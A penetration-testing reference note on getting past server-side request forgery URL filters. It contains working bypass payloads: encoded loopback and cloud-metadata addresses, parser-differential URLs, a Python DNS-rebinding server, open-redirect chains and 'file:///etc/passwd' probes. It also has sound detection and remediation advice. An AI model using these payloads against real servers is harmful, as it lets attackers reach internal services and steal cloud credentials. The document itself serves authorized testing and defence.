# SSRF Filter Bypass

Almost every SSRF filter bypass is the same bug wearing different clothes: the code that *decides* whether a URL is acceptable and the code that *fetches* it are two different parsers, and they disagree about which part of the string is the hostname.

> [!warning] Authorized use only
> These techniques make a server connect somewhere its owner deliberately tried to prevent — typically loopback services, internal management interfaces, or cloud metadata endpoints holding live IAM credentials, systems that are frequently unmonitored precisely because they are "internal". Use only against systems you own or have written authorization to test. Record that a credential or internal service was reachable; do not use it further without explicit permission. DNS-rebinding infrastructure affects every client that resolves your domain, so run it on a zone you control and take it down afterwards.

---

## Overview

You have found a parameter that fetches a URL server-side (see [[Server-Side-Request-Forgery]] for finding it and [[Blind-SSRF]] for confirming it). The application now rejects your payload:

```http
POST /api/v1/import HTTP/1.1
Host: app.example.net
Content-Type: application/json
Content-Length: 52

{"source":"http://169.254.169.254/latest/meta-data/"}
```

```http
HTTP/1.1 400 Bad Request
Content-Type: application/json
Content-Length: 60

{"error":"invalid_url","detail":"destination not permitted"}
```

The temptation is to work through a payload list until something sticks. That works often enough to be a habit and teaches you nothing. The productive question is: **what did the validator actually check, and what will the fetcher actually do?**

There are only four places a filter can go wrong, and every payload in this note is an instance of one of them:

| Failure | The validator's mistake | What you exploit |
|---|---|---|
| **String matching** | Compared text instead of resolving a destination | Alternative encodings of the same address |
| **Parser differential** | Parsed the URL with different rules than the fetcher | Disagreement about where the authority ends |
| **Time-of-check/time-of-use** | Resolved DNS once, then let the fetcher resolve again | DNS rebinding |
| **First-hop-only validation** | Validated the URL you supplied, not the URL finally fetched | Redirects |

The payload collection lives in [[Server-Side-Request-Forgery-(SSRF)-Payloads]]. This note explains the mechanisms, so you can build a payload for a filter nobody has published a bypass for.

---

## The root cause: two parsers, one string

### There is no single definition of "URL"

Two specifications describe how to parse a URL, and they do not agree. **RFC 3986** (2005) defines a generic URI grammar; most server-side libraries implement something close to it — Python's `urllib.parse`, PHP's `parse_url()`, Go's `net/url`, Java's `java.net.URI`. **The WHATWG URL Standard** defines what browsers do: a *state machine* rather than a grammar, deliberately lenient, recovering from malformed input the way browsers historically did. Node's global `URL`, Chrome, Firefox, and any JavaScript validator calling `new URL()` implement it.

The two differ on exactly the characters an attacker controls. That is the whole game.

### The authority grammar

RFC 3986 §3.2 gives the authority component as:

```text
authority = [ userinfo "@" ] host [ ":" port ]
```

Three consequences follow, and each is a bypass:

1. **Everything before the last `@` is userinfo, not the host.** A validator reading left to right, or doing `"expected.com" in url`, sees the wrong thing.
2. **The authority ends at the first `/`, `?`, or `#`.** Any character the validator treats as part of the host but the fetcher treats as a delimiter — or vice versa — is a bypass.
3. **The host need not be dotted-quad text.** It is handed to a name resolver, and resolvers accept far more than validators expect.

### A verified cross-parser differential

Produced by running the same strings through four parsers on the authoring machine: Python 3.13.14 (`urllib.parse.urlsplit`), PHP 8.4.22 (`parse_url`), Go 1.26.4 (`net/url.Parse`), Node 24.18.0 (WHATWG `new URL`).

| Input URL | Python | PHP | Go | Node (WHATWG) |
|---|---|---|---|---|
| `http://expected.com@127.0.0.1/` | `127.0.0.1` | `127.0.0.1` | `127.0.0.1` | `127.0.0.1` |
| `http://expected.com\@127.0.0.1/` | `127.0.0.1` | `127.0.0.1` | **error: invalid userinfo** | **`expected.com`** |
| `http://127.0.0.1:80\@expected.com/` | `expected.com` | `expected.com` | **error: invalid userinfo** | **`127.0.0.1`** |
| `http://expected.com#@127.0.0.1/` | `expected.com` | `expected.com` | `expected.com` | `expected.com` |
| `http://expected.com?@127.0.0.1/` | `expected.com` | `expected.com` | `expected.com` | `expected.com` |
| `http://ⓔⓧⓐⓜⓟⓛⓔ.com/` | literal | literal | literal | **`example.com`** |
| `http://127。0。0。1/` | literal | literal | literal | **`127.0.0.1`** |
| `http:\/\/127.0.0.1/` | no host | no host | no host | **`127.0.0.1`** |

Read the two bolded rows carefully — they are the two halves of a real, exploitable pattern.

**Row 2, the backslash.** WHATWG treats `\` as equivalent to `/`, so `http://expected.com\@127.0.0.1/` has host `expected.com` and path `/@127.0.0.1/`. RFC-style parsers treat `\` as an ordinary character inside userinfo, so the host is `127.0.0.1`. **A Node or JavaScript validator plus a Python, PHP, or Java fetcher is bypassed by a single backslash.**

**Row 3, the same trick inverted.** `http://127.0.0.1:80\@expected.com/` is `expected.com` to Python and PHP but `127.0.0.1` to WHATWG. **A Python validator plus a Node or headless-browser fetcher is bypassed by the same character in the other position.**

This is not theoretical. The architecture that produces it is common: a Node/Express gateway or a JavaScript form validator checks the URL and a Python, PHP, Go, or Java worker performs the fetch — or the reverse, a Python API validating and a headless Chrome renderer fetching. Whenever the validating runtime and the fetching runtime differ, look for this first.

Go's behaviour is worth noting from the defensive side: `net/url.Parse` returns `net/url: invalid userinfo` rather than picking a host. Refusing to parse ambiguous input is correct, and it is why "reject anything that does not round-trip through a strict parser" is a real control.

> [!tip] Identify both runtimes before building a payload
> The `User-Agent` captured in your out-of-band collector (see [[Blind-SSRF]]) identifies the *fetcher*. The `Server` header, error-page format, and framework fingerprints identify the *validator*. If both are the same language and library, parser differentials are a dead end — move to encodings, DNS, and redirects.

---

## Alternative IP encodings

### Why the resolver accepts them

`inet_aton(3)` — behind almost every name-resolution path on Unix — accepts four forms: `a.b.c.d`, `a.b.c`, `a.b`, and `a`, padding missing octets from the trailing value. Each part may be decimal, octal (leading `0`), or hexadecimal (leading `0x`). Nothing in a validator's regex knows this.

All verified with `socket.getaddrinfo()` on the authoring machine:

```text
2130706433      -> 127.0.0.1     # 32-bit decimal: (127 << 24) + 1
0x7f000001      -> 127.0.0.1     # 32-bit hex
017700000001    -> 127.0.0.1     # 32-bit octal
127.1           -> 127.0.0.1     # two-part form
0               -> 0.0.0.0       # routes to the local host
```

`curl 8.20.0` connects for every one of them:

```bash
curl -sv --max-time 2 "http://2130706433:1/" 2>&1 | grep Trying
# *   Trying 127.0.0.1:1...

curl -sv --max-time 2 "http://017700000001:1/" 2>&1 | grep Trying
# *   Trying 127.0.0.1:1...
```

And PHP's own URL validator waves it straight through — verified on PHP 8.4.22:

```php
<?php
var_dump(filter_var("http://2130706433/", FILTER_VALIDATE_URL));
// string(18) "http://2130706433/"    <-- accepted as a valid URL

echo gethostbyname("2130706433");
// 127.0.0.1
?>
```

`FILTER_VALIDATE_URL` is a *syntax* check. Developers routinely mistake it for a safety check. It is not one.

The same arithmetic applies to the metadata address — verified: `169.254.169.254` is decimal `2852039166`, hex `0xa9fea9fe`, octal `0251.0376.0251.0376`.

```http
POST /api/v1/import HTTP/1.1
Host: app.example.net
Content-Type: application/json
Content-Length: 47

{"source":"http://2852039166/latest/meta-data/"}
```

Mixed radix within one address is also legal — `0177.0.0.0x1` — which defeats a regex anticipating one encoding at a time.

### IPv6 and the mapped forms

An IPv4-only validator cannot see an IPv4 address written as IPv6:

```text
[::1]                        # loopback
[::]                         # unspecified; routes to local host
[::ffff:127.0.0.1]           # IPv4-mapped, dotted form
[::ffff:7f00:1]              # IPv4-mapped, hex form — the same address
[0:0:0:0:0:ffff:a9fe:a9fe]   # 169.254.169.254 as IPv4-mapped IPv6
[fd00::]                     # IPv6 unique local
```

Node's WHATWG parser normalises `[::ffff:127.0.0.1]` to `[::ffff:7f00:1]` (verified), so a validator string-matching the dotted form and a fetcher that normalises disagree in the usual way.

Python's `ipaddress` module *does* classify the mapped forms correctly on 3.13 — verified:

```text
::ffff:127.0.0.1          loopback=True   private=True   link_local=False
::ffff:169.254.169.254    loopback=False  private=True   link_local=True
64:ff9b::7f00:1           loopback=False  private=False  link_local=False  ipv4_mapped=None
```

The third row is the gap. `64:ff9b::/96` is the RFC 6052 well-known prefix and `64:ff9b::7f00:1` embeds `127.0.0.1`; on a network with a NAT64 gateway that address reaches loopback, and a validator relying on `is_private` will not stop it. Worth a probe in any IPv6-capable environment.

> [!note] What the encodings do and do not solve
> Every form above is defeated by a validator that **resolves the host and inspects the binary address**, because they all resolve to the same integer. They only beat string matching. When they fail, that tells you the validator resolves — so DNS is your next avenue, not more encodings.

---

## The delimiter payloads

Each of these moves the boundary between "host" and "not host" for one parser but not the other.

```text
https://expected.com@169.254.169.254/latest/meta-data/   # userinfo: host is after the LAST @
https://user@expected.com@169.254.169.254/               # defeats extraction stopping at the FIRST @
https://169.254.169.254#expected.com/                    # fragment: never sent on the wire
https://169.254.169.254%23expected.com/                  # same, encoded for a nested URL
https://169.254.169.254?expected.com                     # query delimiter ends the authority
http://expected.com\@169.254.169.254/                    # WHATWG: expected.com | Python/PHP: link-local
http://169.254.169.254:80\@expected.com/                 # WHATWG: link-local | Python/PHP: expected.com
http:\/\/169.254.169.254/                                # WHATWG: link-local | Python/PHP: no host at all
%68%74%74%70://169.254.169.254/                          # the scheme itself, percent-encoded
http://169.254.169.254%2f@expected.com/                  # encoded slash trapped inside userinfo
Http://127.0.0.1  hTTp://LOCALHOST                       # case, against startswith / substring checks
http://169.254.169.254%00.expected.com/                  # null truncation in a C-backed fetch path
```

Notes on the non-obvious ones. PortSwigger's Academy gives the canonical allow-list form as `https://expected-host:fakepassword@evil-host` — a fake password is enough, because everything before the last `@` is userinfo. The **reverse** fragment form (`https://expected.com#@169.254.169.254/`) resolves to `expected.com` on all four parsers, so it is *not* a bypass on its own; it only works where the validator strips the fragment before checking and the fetcher does not. **Double encoding** (`%2568` for `%68`) defeats a validator that decodes exactly once — a common off-by-one when the value passes through a gateway that decodes on the way in. And verified on PHP 8.4.22: `parse_url("http://expected.com%2f@127.0.0.1/")` returns host `127.0.0.1`, because the encoded slash stays inside userinfo rather than terminating the authority.

---

## Unicode normalisation

The WHATWG URL Standard applies IDNA/UTS-46 mapping to the host before resolution. That mapping is aggressive and folds characters no ASCII comparison will match. Verified in Node 24.18.0:

```text
http://ⓔⓧⓐⓜⓟⓛⓔ.com/   ->  host = example.com     # enclosed alphanumerics, U+24D4 etc.
http://127。0。0。1/       ->  host = 127.0.0.1       # U+3002 IDEOGRAPHIC FULL STOP mapped to "."
```

Related label separators worth trying: U+FF0E FULLWIDTH FULL STOP and U+FF61 HALFWIDTH IDEOGRAPHIC FULL STOP. Python and PHP leave both strings untouched (verified) — no IDNA mapping in `urlsplit`/`parse_url` — so the differential runs both ways: a non-mapping validator plus a mapping fetcher gets `ⓔⓧⓐⓜⓟⓛⓔ.com` past a deny-list on `example.com`, and a mapping validator plus a non-mapping fetcher gets it past an *allow*-list for `example.com` onto a literal Unicode name you registered.

The mechanism is **IDNA/UTS-46 mapping, not Unicode NFKC**. NFKC does fold `ⓔⓧⓐⓜⓟⓛⓔ.com` to `example.com` (verified) but leaves U+3002 alone — the ideographic-full-stop bypass comes from UTS-46's label-separator rules. If you are reasoning about which library folds which character, that distinction matters.

---

## DNS-based bypasses

When encodings and parser tricks both fail, the validator is resolving the hostname. DNS is now the attack surface.

### Names that simply resolve where you want

You do not need to bypass a string check if a legitimate, publicly-resolvable hostname points at the target. Verified live against `1.1.1.1`:

```bash
dig +short A localtest.me @1.1.1.1                 # 127.0.0.1
dig +short A 127.0.0.1.nip.io @1.1.1.1             # 127.0.0.1
dig +short A 169.254.169.254.nip.io @1.1.1.1       # 169.254.169.254
dig +short A spoofed.burpcollaborator.net @1.1.1.1 # 127.0.0.1
```

`spoofed.burpcollaborator.net` is maintained by PortSwigger and named in their Academy material for exactly this. Registering your own domain with an `A` record pointing at `169.254.169.254` costs a few dollars and is more reliable than depending on a third party. This defeats **string-based** validation completely and permanently. It does not defeat resolve-then-check.

### DNS rebinding: defeating resolve-then-check

A validator that resolves, inspects the address, then hands the *original URL string* to the fetcher has a time-of-check/time-of-use gap. The fetcher resolves again, and DNS is allowed to answer differently.

```python
#!/usr/bin/env python3
# rebind.py — authoritative responder that alternates A records with TTL 0.
# Delegate rebind.yourdomain.tld to this host with an NS record first.
import socketserver, struct, itertools

ANSWERS = itertools.cycle([b"\x5d\xb8\xd8\x22",    # 93.184.216.34   benign, public
                           b"\xa9\xfe\xa9\xfe"])   # 169.254.169.254 the real target

class DNS(socketserver.BaseRequestHandler):
    def handle(self):
        data, sock = self.request
        end = data.index(b"\x00", 12) + 5           # null label + qtype + qclass
        qtype = struct.unpack(">H", data[end - 4:end - 2])[0]
        ancount = b"\x00\x01" if qtype == 1 else b"\x00\x00"
        pkt = data[:2] + b"\x81\x80\x00\x01" + ancount + b"\x00\x00\x00\x00" + data[12:end]
        if qtype == 1:                              # answer A records only
            rdata = next(ANSWERS)
            pkt += b"\xc0\x0c\x00\x01\x00\x01" + struct.pack(">I", 0) + b"\x00\x04" + rdata
            print(f"[dns] A -> {'.'.join(str(b) for b in rdata)}  TTL 0")
        sock.sendto(pkt, self.client_address)

socketserver.UDPServer(("0.0.0.0", 53), DNS).serve_forever()
```

The exploitation timeline:

```text
t=0.00  attacker  ->  app        POST {"source":"http://rebind.attacker.tld/latest/meta-data/"}
t=0.01  app       ->  resolver   A? rebind.attacker.tld
t=0.02  resolver  ->  app        93.184.216.34    (TTL 0)
t=0.02  app validator            public, not on the deny-list -> ACCEPT
t=0.03  app fetcher ->  resolver A? rebind.attacker.tld    <-- second lookup, TTL expired
t=0.04  resolver  ->  app        169.254.169.254  (TTL 0)
t=0.05  app       ->  169.254.169.254   GET /latest/meta-data/
```

Two properties make this work, and both are worth understanding rather than memorising:

1. **The validator handed a *name* to the fetcher, not an address.** Had it connected to the IP it validated, there would be no second lookup and no gap.
2. **The resolver honoured a short TTL.** Many resolvers enforce a floor (30s is common) and some pin the first answer for the process lifetime. Where the floor bites, widen the gap instead: find a code path where validation and fetch are separated by a queue, a retry, or a scheduled job. Asynchronous webhook delivery — the same architecture that produces [[Blind-SSRF]] — is ideal, because the fetch may happen minutes after validation.

A round-robin variant avoids TTL problems entirely: return both addresses in one answer, or alternate on every query regardless of caching, and retry until the fetch lands on the target answer. Noisy, but it needs no control over resolver behaviour.

> [!caution] Rebinding is intrusive
> A rebinding domain misdirects every client that resolves it, not just the target. Scope it to a dedicated subdomain, run it only during the test window, and take the delegation down afterwards.

---

## Open-redirect chaining

The most reliable bypass in this note, and the one most often forgotten, because it requires no cleverness about parsers at all. If the fetcher follows redirects, the validator only ever sees the first hop.

```http
POST /api/v1/import HTTP/1.1
Host: app.example.net
Content-Type: application/json
Content-Length: 71

{"source":"https://partner.example.com/out?next=http://169.254.169.254/"}
```

The validator resolves `partner.example.com`, finds a public address on the allow-list, and accepts. The fetcher receives:

```http
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/iam/security-credentials/
Content-Length: 0
```

…and follows it. Every control the validator implemented is now irrelevant.

- **Find the redirector inside the allow-list.** Login flows (`?returnUrl=`), marketing click-trackers (`?url=`), CDN and image-resizing endpoints, and OAuth `redirect_uri` handlers on the *allowed* domain are the usual candidates. An open redirect on an allow-listed host is a full SSRF filter bypass — which is why "open redirect is low severity" is a claim that needs qualifying.
- **Your own host is a redirector.** Where only a deny-list exists, you do not need theirs; the two-stage probe in [[Blind-SSRF]] doubles as the delivery mechanism.
- **Vary the status code and the scheme.** PortSwigger's Academy advises trying *"different redirect codes, as well as different protocols for the target URL."* `301`, `302`, `303`, `307`, and `308` are handled differently by different clients, and a `Location:` carrying `gopher://`, `file://`, or `dict://` sometimes passes a scheme check applied only to the submitted URL — see [[Protocol-Smuggling-via-SSRF]].

Recall from [[Blind-SSRF]] which clients follow redirects by default: `python-requests` and Go's `net/http` do; `curl` does not unless `-L` / `CURLOPT_FOLLOWLOCATION` is set. The `User-Agent` in your collector log answers this before you spend time on it.

---

## A testing procedure

Work the filter, not the payload list. Each step tells you what the validator does, and therefore which family to try next.

1. **Send a hostname you control that resolves publicly.** Fetched? There is no allow-list, only a deny-list — go to step 2. Rejected? There is an allow-list — jump to steps 5 and 6.
2. **Send `http://127.0.0.1/`, then `http://2130706433/`.** If the second is accepted, the check is string-based and every encoding here is available.
3. **If encodings fail, send a hostname you control that resolves to `127.0.0.1`** (`localtest.me`, `127.0.0.1.nip.io`, your own record). Accepted means the validator never resolves. Rejected means it does — go to step 4.
4. **Attempt DNS rebinding.** Accepted means it resolves but re-resolves at fetch time. Consistently rejected means it connects to the validated address, which is the correct implementation — move to steps 5 and 6.
5. **Test the parser differential.** Fingerprint the validating and fetching runtimes. If they differ, work the backslash rows first, then `@`, `#`, `?`, encoding, and Unicode.
6. **Test redirect following** with the two-stage probe. If redirects are followed, look for an open redirect on an allow-listed host — this beats every other technique and is unaffected by how good the URL parsing is.
7. **Test the scheme check separately from the host check.** `file:///etc/passwd`, `gopher://`, `dict://` — a filter frequently validates the host and forgets the scheme entirely.

---

## Impact

| Bypass achieved | Consequence |
|---|---|
| Deny-list defeated by encoding | Loopback and RFC 1918 reachable; internal port scanning |
| Parser differential | Arbitrary destination despite a validator that looks correct in code review |
| Wildcard-DNS or attacker-controlled `A` record | Every string-based control permanently defeated |
| DNS rebinding | Resolve-then-check validators defeated; arbitrary destination |
| Open-redirect chain | Allow-list defeated entirely; usually the shortest path to metadata |
| Scheme check missed | Local file read, or arbitrary TCP interaction via `gopher://` |
| Any of the above reaching `169.254.169.254` | Live IAM credential theft; see [[SSRF-to-Cloud-Metadata]] |

Severity follows the destination reached, not the cleverness of the bypass. A parser differential that only reaches the public internet is a Medium; the same differential reaching a metadata endpoint is a Critical.

---

## Detection

- **DNS answers in private, loopback, or link-local space for public names.** The single highest-fidelity detection for the whole class: it catches wildcard-DNS bypasses and rebinding at once, and legitimate traffic essentially never produces it. Configure the application-tier resolver to refuse — or at minimum alert on — any external zone answering with `127.0.0.0/8`, `169.254.0.0/16`, RFC 1918, or `::1`. This is DNS response-policy (RPZ) territory.
- **Repeated queries for the same name with changing answers.** Rebinding's fingerprint. Alert when a name's answer changes between two lookups inside the delivery window, and on TTLs of 0–5 seconds from external zones.
- **A web server initiating connections it never normally makes.** Baseline egress per service identity. Front ends do not open TCP 22, 3306, 6379, 11211, or 8500 to loopback or RFC 1918 addresses, and do not connect to a first-seen internet host. When one does, that is the internal-scan phase; the timing bimodality (fast-refusal cluster, slow-timeout cluster) stays visible even when the payload strings are obfuscated. Any connection to `169.254.169.254` or `fd00:ec2::254` from a process that is not the cloud agent deserves its own rule — near-zero false positives, highest-impact outcome.
- **Log the raw parameter *and* the resolved destination** — scheme, submitted host, resolved IP, port. Without the resolved IP you cannot retrospectively tell whether `2852039166`, `spoofed.example.com`, or `ⓔⓧⓐⓜⓟⓛⓔ.com` went somewhere it should not have. Rules worth writing over the submitted value: an all-digit or `0x`-prefixed host, a leading-zero octet, a bracketed IPv6 literal, `@` or `#` or `\` anywhere in the value, a non-`http(s)` scheme, and any percent sequence that decodes to another percent sequence.
- **Redirect chains ending in private space.** If fetches go through a forward proxy, log every hop — a `302` from an allow-listed host to link-local is unambiguous exploitation, and invisible if you only log the submitted URL. Route the proxy's denials to the SIEM rather than discarding them.
- **Cloud audit-log correlation.** An instance role's credentials used from an IP outside the VPC confirms credential theft even when the fetch that stole them was never observed.

---

## Remediation

### Why allow-lists beat deny-lists

Everything above is one argument made eight ways: **a deny-list must enumerate every representation of every forbidden destination, and the representation space is unbounded.** Decimal, octal, hex, mixed radix, short forms, IPv6, IPv4-mapped, NAT64-embedded, IDNA-mapped Unicode, percent-encoded, double-encoded, userinfo-shifted, fragment-truncated, DNS-pointed, and redirect-reached are not thirteen bugs — they are thirteen samples from an infinite set, and new ones appear whenever a parser is updated. An allow-list inverts the burden: it enumerates the small, finite, known set of destinations the feature legitimately needs, and everything else — including representations nobody has invented yet — fails closed.

OWASP's SSRF Prevention Cheat Sheet states it plainly: *"Deny-lists are bypass-prone. Prefer allow-lists."* Where the destination genuinely cannot be known in advance, the cheat sheet's Case 2 concedes that *"the block-list approach is not an impenetrable wall, it is the best solution"* — an unusually candid admission that this configuration is not fully defensible, and a strong argument for redesigning the feature so it falls into Case 1.

### The controls, in priority order

1. **Do not accept a destination from the user.** Accept an identifier; map it server-side to a URL from a fixed table. Every technique in this note becomes inapplicable.
2. **Allow-list the host, scheme, and port explicitly** — exact hostnames, `https` only in almost every case. Not a regex over the URL; a comparison against a list.
3. **Resolve once, validate the resolved address, then connect to *that address*.** This closes the rebinding gap structurally. Reject loopback, link-local (`169.254.0.0/16`, `fe80::/10`), RFC 1918, CGNAT (`100.64.0.0/10`), multicast, the unspecified address, `64:ff9b::/96`, and the IPv4-mapped IPv6 forms of all of them — validating **every** address returned, not just the first — then open the socket to the validated IP and set the `Host` header from the original name. OWASP advises exactly this: *"retrieve all the IP addresses behind the domain name provided"* and validate each.
4. **Use one strict URL parser and reject anything it will not parse cleanly**, then **parse and validate in the same runtime that fetches**. Go's `net/url` refusing `invalid userinfo` is the model: if a URL does not round-trip — parse, re-serialise, compare — reject it rather than guessing. This kills the entire parser-differential family, including forms not yet discovered. The differential exists because two languages disagreed, so a Node gateway's approval means nothing to a Python worker: the worker must re-validate with its own parser immediately before connecting.
5. **Disable redirect following.** OWASP: *"Disable the support for the following of the redirection in your web client in order to prevent the bypass of the input validation."* If redirects are required, re-run controls 2–4 on every hop and cap the chain length.
6. **Normalise before you compare, and compare after normalising.** If Unicode hostnames must be accepted, apply IDNA/UTS-46 mapping *first*, then validate the resulting A-label. Validating the pre-mapping string and fetching the post-mapping name is the same bug in a different coat.
7. **Do not use syntax validators as safety validators.** `filter_var($url, FILTER_VALIDATE_URL)` accepts `http://2130706433/` — verified. `new URL()` not throwing means the string was parseable, not that the destination is acceptable. Both are necessary; neither is sufficient.
8. **Default-deny egress from the application tier**, through an audited forward proxy enforcing the same allow-list independently. This is the control that holds when the application-layer check is bypassed, and it produces the detection signal above.
9. **Enforce IMDSv2 with `HttpTokens: required` and `HttpPutResponseHopLimit: 1`**, and rely on the required metadata headers on GCP (`Metadata-Flavor: Google`) and Azure (`Metadata: true`). A plain `GET` cannot obtain a session token, so this keeps the worst outcome off the table even when a bypass succeeds. Pair it with least-privilege roles and short credential lifetimes so what is stolen is worth little.

---

## References

- PortSwigger Web Security Academy — Server-side request forgery (SSRF) — <https://portswigger.net/web-security/ssrf>
- PortSwigger Web Security Academy — Blind SSRF vulnerabilities — <https://portswigger.net/web-security/ssrf/blind>
- OWASP — Server Side Request Forgery Prevention Cheat Sheet — <https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html>
- OWASP Web Security Testing Guide — Testing for Server-Side Request Forgery — <https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-Side_Request_Forgery>
- RFC 3986 — Uniform Resource Identifier (URI): Generic Syntax — <https://datatracker.ietf.org/doc/html/rfc3986>
- WHATWG URL Standard — <https://url.spec.whatwg.org/>
- Unicode Technical Standard #46 — Unicode IDNA Compatibility Processing — <https://www.unicode.org/reports/tr46/>
- RFC 6052 — IPv6 Addressing of IPv4/IPv6 Translators (the `64:ff9b::/96` well-known prefix) — <https://datatracker.ietf.org/doc/html/rfc6052>
- PHP Manual — Validate filters (`FILTER_VALIDATE_URL`) — <https://www.php.net/manual/en/filter.filters.validate.php>
- CWE-918: Server-Side Request Forgery (SSRF) — <https://cwe.mitre.org/data/definitions/918.html>
- CWE-601: URL Redirection to Untrusted Site ('Open Redirect') — <https://cwe.mitre.org/data/definitions/601.html>

> [!note] On verified detail
> The cross-parser differential table, the `inet_aton` encoding results, the `ipaddress` classifications, the Unicode mapping results, and the `filter_var` behaviour were produced by executing the shown code on the authoring machine — Python 3.13.14, PHP 8.4.22, Go 1.26.4, Node 24.18.0, curl 8.20.0 — and are accurate for those versions. Parser behaviour changes between releases; re-run the checks against the target's actual runtime versions before asserting a differential in a report. The DNS results were resolved live against `1.1.1.1` at the time of writing.

---

## Related

- [[Server-Side-Request-Forgery]] — the parent technique, vulnerable PHP lab code, and the error/boolean/time-based detection oracles.
- [[Server-Side-Request-Forgery-(SSRF)-Payloads]] — the payload collection these mechanisms generate; the quick reference once you understand the why.
- [[Blind-SSRF]] — confirming the fetch and fingerprinting the client library, which tells you which bypass family applies.
- [[SSRF-to-Cloud-Metadata]] — the destination most of these bypasses are aimed at.
- [[Protocol-Smuggling-via-SSRF]] — what becomes possible once the scheme check is also bypassed.
- [[Routing-Based-SSRF]] — reaching internal hosts through the `Host` header, where there is no URL to filter at all.
- [[SSRF-via-Flawed-Request-Parsing]] — front-end/back-end parsing disagreement: the same root cause applied to HTTP framing rather than URLs.
- [[HTTP-Host-Header-Attacks]] — the wider host-header attack class.
- [[CRLF-injection]] — injecting headers into the outgoing fetch, which defeats metadata services that rely on a required header.
- [[File-Inclusion-Vulnerability]] — shares the stream-wrapper primitive; the same encoding tricks apply to path filters.
- [[Misconfiguration-Vulnerabilities]] — the `php.ini` and egress settings that widen or close this surface.
- [[Generic-Payloads]] — metacharacter probes for locating the injectable parameter in the first place.
